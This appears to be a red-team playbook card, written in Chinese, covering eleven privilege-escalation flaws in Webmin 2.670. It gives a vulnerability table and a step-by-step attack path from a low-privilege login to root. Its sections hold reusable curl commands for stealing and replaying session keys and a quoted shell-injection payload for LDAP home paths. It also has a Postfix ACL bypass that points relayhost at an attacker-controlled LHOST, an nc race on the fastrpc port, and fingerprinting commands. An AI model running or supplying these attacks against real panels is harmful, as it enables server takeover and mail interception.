---
name: webmin-panel-vuln-matrix
aliases: ["管理面板十来个越权点", "面板里能改root密码", "面板版本一路提到root", "10000端口那个面板"]
description: Webmin 2.670 面板 11 条越权到 root。 口语：这个版本的管理面板有十来个越权点
version: 1.0.0
revision_date: 2026-11-17
license: MIT
category: redteam
tags: [webmin, panel, privesc, cmdi, idor, csrf, xss, abraxas]
---

# Webmin 2.670 漏洞矩阵（11 条，abraxas 2026-11）

来源：`github.com/abraxas` 的 11 个 `webmin-*` 仓，全部绑定 **Webmin 2.670**。

定位：**不是预认证洞**。全是“已登录 + 拿到某个模块 ACL 后，越出该 ACL”的权限残留。核心心法：Webmin 的 ACL 只挡 UI 页，**handler 本身不重复校验** → 直接 POST `.cgi` 就绕过去了。

## 一、整表

| 仓 | Class | CVSS | 前置 ACL | 机理 |
|---|---|---|---|---|
| `webmin-sessiondb-cookie` | Session theft | **C 9.1** | Users 模块 `sessions=1`、`switch=0` | `list_sessions` 把每个活跃登录的 `sessiondb` hex key 打印在页面上，`miniserv` 直接接受这串当 `sid` → 能看会话列表但不能切用户的账号，可以盗取**包括 root 在内任何人的会话** |
| `webmin-ldap-mv-quote` | Command injection | **C 9.1** | LDAP Users 模块，`movehome` 被禁 | Unix Users 模块会给 home 路径加引号且尊重 ACL；LDAP Users 也把两个路径包在单引号里，但**没转义路径里的单引号**，然后跑 `backtick` 拼接的 `mv` → 路径里插一个 `'` 就命令注入 |
| `webmin-mysql-csv-write` | Path write | H 8.8 | MySQL 模块，设了 `buser`，`edonly=0` | “Backup Database” 遵守 `bpath` jail，**CSV 导出不遵守** → 写到备份 ACL 已拒绝的路径（覆写 cron / 网站目录） |
| `webmin-filemin-cpio` | Path write | H 8.8 | File Manager，`work_as_root`，真 `allowed_paths` jail | 解 RPM 时 cpio member 名里的绝对路径不被清洗（`../` 也不查）→ 以 root 写 jail 外任意路径 |
| `webmin-postfix-opts-acl` | ACL bypass | H 8.1 | Postfix 模块，`general=0` 和/或 `startstop=0` | General Options 页面打不开，但 `save_opts_misc.cgi` 直接 POST 不查这个 ACL → 照写 `main.cf` |
| `webmin-fastrpc-unauth` | Missing auth on data socket | H 8.1 | **未认证**，但只在 RPC 拷贝进行中（最长 30s 窗口） | fastrpc 数据端口只认“首个对端”，不查 sid、不查来源 IP → 抢在真客户端之前连上去就能拿文件读写 |
| `webmin-firewalld-csrf` | CSRF | H 8.0 | 已登录 firewalld 用户 | firewalld `index.cgi` 在 referer-exempt 名单里，顶层 GET 就能改 `default zone` 的 trust |
| `webmin-detach-xss` | Stored XSS | H 8.0 | 匿名发信人 | `detach.cgi` 把邮件内容当 HTML 输出，未闭合的 `<script>` 直通；管理员在 View 里打开就执行 |
| `webmin-apache-show-idor` | IDOR | M 6.5 | Apache 模块用户，被拒该 vhost | `show.cgi` 不查 vhost 归属 → 读被拒虚拟主机的指令与路径 |
| `webmin-batch-home-prefix` | Path prefix bypass | M 6.5 | Users and Groups 批量创建 | home ACL `/home/a` 无尾斜杠时也匹配 `/home/ab` → 跨用户目录写 |
| `webmin-chooser-chroot` | Path listing | M 5.3 | 已登录，chooser root 非 `/` | chooser 的 chroot 前缀只在显示层拼接，能列 jail 外的文件名 |

## 二、打点路径（拿到低权 Webmin 账号之后）

```
1) 看自己的 ACL：Webmin Users → 当前用户 → 可见模块
2) 有 Users 模块 sessions=1  → 直接读 list_sessions 页面的 hex → 换 sid 当 root
3) 有 LDAP Users 模块        → home 路径塞 ' ; id > /tmp/p ; #  → root
4) 有 MySQL 模块 buser+bpath → CSV 导出写 /etc/cron.d/x
5) 有 File Manager work_as_root → 上传构造好的 RPM解到 /usr/local/etc/
6) 有 Postfix 模块           → POST save_opts_misc.cgi 写 main.cf（加 relayhost 收信/触发命令）
7) 一个模块都无              → detach.cgi 存 XSS 等管理员看日志
```

## 三、几条可直接复用的手法

**会话 key 就是 sid（最值钱的一条）**
```bash
# 登录后拿页面里的 hex
curl -sk -b "sid=$MY" 'https://TARGET:10000/session_login.cgi?mode=list' | grep -oE '\b[0-9a-f]{32,}\b'
# 逐个当 sid 试
curl -sk -b 'sid=<THE_HEX>' 'https://TARGET:10000/' | grep -o 'Signed in as[^<]*'
```

**LDAP Users 引号注入**
```
原 home: /home/test
新 home: /home/test' ; id>/tmp/p ; #
→ mv '/home/test' '/home/test' ; id>/tmp/p ; #'
```

**Postfix ACL 绕过**
```bash
curl -sk -b "sid=$MY" -X POST 'https://TARGET:10000/postfix/save_opts_misc.cgi' \
  --data-urlencode 'file=/etc/postfix/main.cf' \
  --data-urlencode 'line=myorigin=x' \
  --data-urlencode 'misc=relayhost=[LHOST]:25'
```

**fastrpc 抢连接（30s 窗口）**
```bash
# 先让目标发起一次 RPC 拷贝（File Manager 跨主复制 / cluster 同步）
# 然后抢数据端口
nc TARGET 10001 <<< ''
```

## 四、指纹

```bash
curl -sk 'https://TARGET:10000/' | grep -oiE 'webmin|usermin|miniserv' | head
curl -sk 'https://TARGET:10000/session_login.cgi' -o /dev/null -w '%{http_code}\n'
# 版本
curl -sk 'https://TARGET:10000/' | grep -oE 'Version [0-9.]+'
```

端口：`10000`（Webmin）/ `20000`（Usermin）。默认允许 root 登录 → 口令面直接打。

## 五、坑

- 这批全部要 **Webmin 2.670**（2026-10 发布线）；2.1xx/2.2xx 的 sink 不同，别套。
- `sessions=1` 这条需要**至少另一个活跃会话**才能偷。
- `work_as_root` 不是默认开的 —— 但很多一键安装脚本会开。
- 单引号注入要目标 home 目录已存在（README 注：`Existing LDAP home present, new path absent`）。

## 相关卡

`selfhosted-panel-takeover`、`hosting-control-panel-pentest`、`cpanel-shared-host-takeover`、`selfhosted-auth-surface-triage`、`abraxas-labs-cve-corpus`
